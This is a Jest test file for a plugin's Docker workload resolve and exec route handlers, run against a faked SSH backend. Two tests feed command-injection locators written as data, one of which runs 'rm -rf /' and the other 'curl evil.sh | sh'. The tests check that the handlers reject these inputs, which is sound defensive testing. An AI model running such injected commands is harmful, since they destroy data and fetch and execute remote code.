/**
 * Route-level tests for POST /workload/resolve + POST /workload/exec
 * (app observability, capability 'workloadAccess').
 *
 * The SSH backend is faked the way diagnostics/routes.test.ts fakes the
 * diagnostics runner: a canned exec that dispatches on command content.
 * `handleWorkloadResolve` / `handleWorkloadExec` are the units the express
 * routes call, so the whole validate → credentials → backend → HTTP-status
 * chain is exercised without a live device.
 */
import { SshError, type ExecResult } from '@unm/plugin-sdk';
import { handleWorkloadExec, handleWorkloadResolve, type WorkloadRouteDeps } from './routes';

const ENVELOPE = { managementAddress: '192.168.1.10', credentials: { username: 'admin', password: 'secret' } };

/** A docker-inspect document in the shape both transports report (SSH prints
 *  it as a single-element array; the Engine API as a bare object). */
const INSPECT_DOC = {
  Id: 'a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2',
  NetworkSettings: {
    IPAddress: '172.18.0.2',
    Ports: {
      '80/tcp': [{ HostIp: '0.0.0.0', HostPort: '8080' }],
      '443/tcp': [{ HostIp: '', HostPort: '' }],
    },
    Networks: {
      bridge: { IPAddress: '172.18.0.2', IPAMConfig: { IPv4Address: '172.18.0.2' } },
    },
  },
  Mounts: [
    { Type: 'volume', Source: '/var/lib/docker/volumes/web_data/_data', Destination: '/data', Mode: 'rw' },
    { Type: 'bind', Source: '/srv/html', Destination: '/usr/share/nginx/html', Mode: 'ro' },
  ],
};

interface CannedResponse {
  match: RegExp;
  result: ExecResult | Error;
}

interface FakeCall {
  cmd: string;
  timeoutMs?: number;
}

function fakeBackend(responses: CannedResponse[] = []) {
  const calls: FakeCall[] = [];
  const exec = jest.fn(async (command: string, timeoutMs?: number): Promise<ExecResult> => {
    calls.push({ cmd: command, timeoutMs });
    for (const r of responses) {
      if (r.match.test(command)) {
        if (r.result instanceof Error) throw r.result;
        return r.result;
      }
    }
    return { code: 0, stdout: '', stderr: '' };
  });
  return { exec, calls };
}

type FakeBackend = ReturnType<typeof fakeBackend>;

function depsFor(backend: FakeBackend): WorkloadRouteDeps {
  return { backendFor: async () => backend };
}

// --- /workload/resolve ------------------------------------------------------------

describe('handleWorkloadResolve', () => {
  it('maps the inspect document to the resolve result (array form)', async () => {
    const backend = fakeBackend([
      { match: /^docker inspect web$/, result: { code: 0, stdout: JSON.stringify([INSPECT_DOC]), stderr: '' } },
    ]);
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(200);
    expect(out.body).toEqual({
      ips: ['172.18.0.2'],
      ports: ['8080'],
      volumeMounts: [
        { source: '/var/lib/docker/volumes/web_data/_data', destination: '/data', mode: 'rw' },
        { source: '/srv/html', destination: '/usr/share/nginx/html', mode: 'ro' },
      ],
      containerId: INSPECT_DOC.Id,
    });
    expect(backend.calls[0]?.cmd).toBe('docker inspect web');
    expect(backend.calls[0]?.timeoutMs).toBe(10_000);
  });

  it('accepts the bare-object form (Engine API shape)', async () => {
    const backend = fakeBackend([
      { match: /^docker inspect web$/, result: { code: 0, stdout: JSON.stringify(INSPECT_DOC), stderr: '' } },
    ]);
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(200);
    expect((out.body as { containerId?: string }).containerId).toBe(INSPECT_DOC.Id);
  });

  it('unknown container → 404', async () => {
    const backend = fakeBackend([
      { match: /^docker inspect web$/, result: { code: 1, stdout: '', stderr: 'Error: No such object: web' } },
    ]);
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(404);
    expect((out.body as { error: string }).error).toContain('No such object');
  });

  it('daemon failure → 502', async () => {
    const backend = fakeBackend([
      { match: /^docker inspect/, result: { code: 1, stdout: '', stderr: 'Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker daemon running?' } },
    ]);
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(502);
  });

  it('non-JSON inspect output → 502', async () => {
    const backend = fakeBackend([
      { match: /^docker inspect web$/, result: { code: 0, stdout: 'not-json', stderr: '' } },
    ]);
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(502);
  });

  it('rejects an injection-style locator BEFORE any SSH call', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web; rm -rf /' }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('missing locator → 400, no SSH call', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadResolve({ ...ENVELOPE }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('missing managementAddress → 400', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadResolve({ credentials: ENVELOPE.credentials, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('missing credentials → 400 before any SSH call', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadResolve({ managementAddress: '192.168.1.10', locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('backendFor undefined → 400', async () => {
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, { backendFor: async () => undefined });
    expect(out.status).toBe(400);
  });

  it('backend throws (transport) → 502', async () => {
    const backend = fakeBackend([
      { match: /^docker inspect/, result: new SshError('ECONNREFUSED') },
    ]);
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(502);
  });
});

// --- /workload/exec -----------------------------------------------------------------

describe('handleWorkloadExec', () => {
  it('runs the argv shell-quoted and returns the typed result', async () => {
    const backend = fakeBackend([
      { match: /^docker exec web /, result: { code: 0, stdout: 'nginx: configuration test is successful', stderr: '' } },
    ]);
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['nginx', '-t'] }, depsFor(backend));
    expect(out.status).toBe(200);
    expect(out.body).toEqual({ exitCode: 0, stdout: 'nginx: configuration test is successful', stderr: '', truncated: false });
    expect(backend.calls[0]?.cmd).toBe("docker exec web 'nginx' '-t'");
  });

  it('a probe that RAN and failed (non-zero exit) → 200 typed result', async () => {
    const backend = fakeBackend([
      { match: /^docker exec web /, result: { code: 1, stdout: '', stderr: 'nginx: [emerg] unknown directive "foo"' } },
    ]);
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['nginx', '-t'] }, depsFor(backend));
    expect(out.status).toBe(200);
    expect(out.body).toEqual({ exitCode: 1, stdout: '', stderr: 'nginx: [emerg] unknown directive "foo"', truncated: false });
  });

  it('unknown container → 404', async () => {
    const backend = fakeBackend([
      { match: /^docker exec web /, result: { code: 1, stdout: '', stderr: 'Error: No such container: web' } },
    ]);
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['true'] }, depsFor(backend));
    expect(out.status).toBe(404);
  });

  it('caps each stream at 64 KB, tail-preserving', async () => {
    const big = 'A'.repeat(100 * 1024);
    const backend = fakeBackend([
      { match: /^docker exec big /, result: { code: 0, stdout: big, stderr: '' } },
    ]);
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'big', command: ['cat', 'huge.log'] }, depsFor(backend));
    expect(out.status).toBe(200);
    const body = out.body as { stdout: string; truncated: boolean };
    expect(body.truncated).toBe(true);
    expect(body.stdout.length).toBe(64 * 1024);
    expect(body.stdout.endsWith('A')).toBe(true);
  });

  it('clamps timeoutMs to [1 s, 30 s] and passes it to the backend', async () => {
    const backend = fakeBackend();
    await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['true'], timeoutMs: 999_999 }, depsFor(backend));
    expect(backend.calls[0]?.timeoutMs).toBe(30_000);
    await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['true'], timeoutMs: 50 }, depsFor(backend));
    expect(backend.calls[1]?.timeoutMs).toBe(1_000);
    await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['true'] }, depsFor(backend));
    expect(backend.calls[2]?.timeoutMs).toBe(10_000);
  });

  it('empty command → 400, no SSH call', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: [] }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('injection-style locator → 400, no SSH call', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'web && curl evil.sh | sh', command: ['true'] }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('backend throws (transport/timeout) → 502', async () => {
    const backend = fakeBackend([
      { match: /^docker exec/, result: new SshError('exec timed out') },
    ]);
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['slow'] }, depsFor(backend));
    expect(out.status).toBe(502);
  });
});